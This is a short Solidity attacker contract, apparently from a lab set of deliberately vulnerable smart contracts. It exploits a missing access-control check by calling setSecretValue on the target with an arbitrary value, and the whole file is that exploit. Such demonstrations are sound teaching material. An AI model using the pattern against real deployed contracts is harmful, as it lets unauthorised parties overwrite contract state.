// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/AccessControlVulnerable.sol";

contract AccessControlAttack {
    AccessControlVulnerable public target;

    constructor(address _target) {
        target = AccessControlVulnerable(_target);
    }

    // Exploit: there is no access-control check.
    function attack(uint256 _maliciousValue) external {
        target.setSecretValue(_maliciousValue);
    }

    function getSecretValue() external view returns (uint256) {
        return target.secretValue();
    }
}
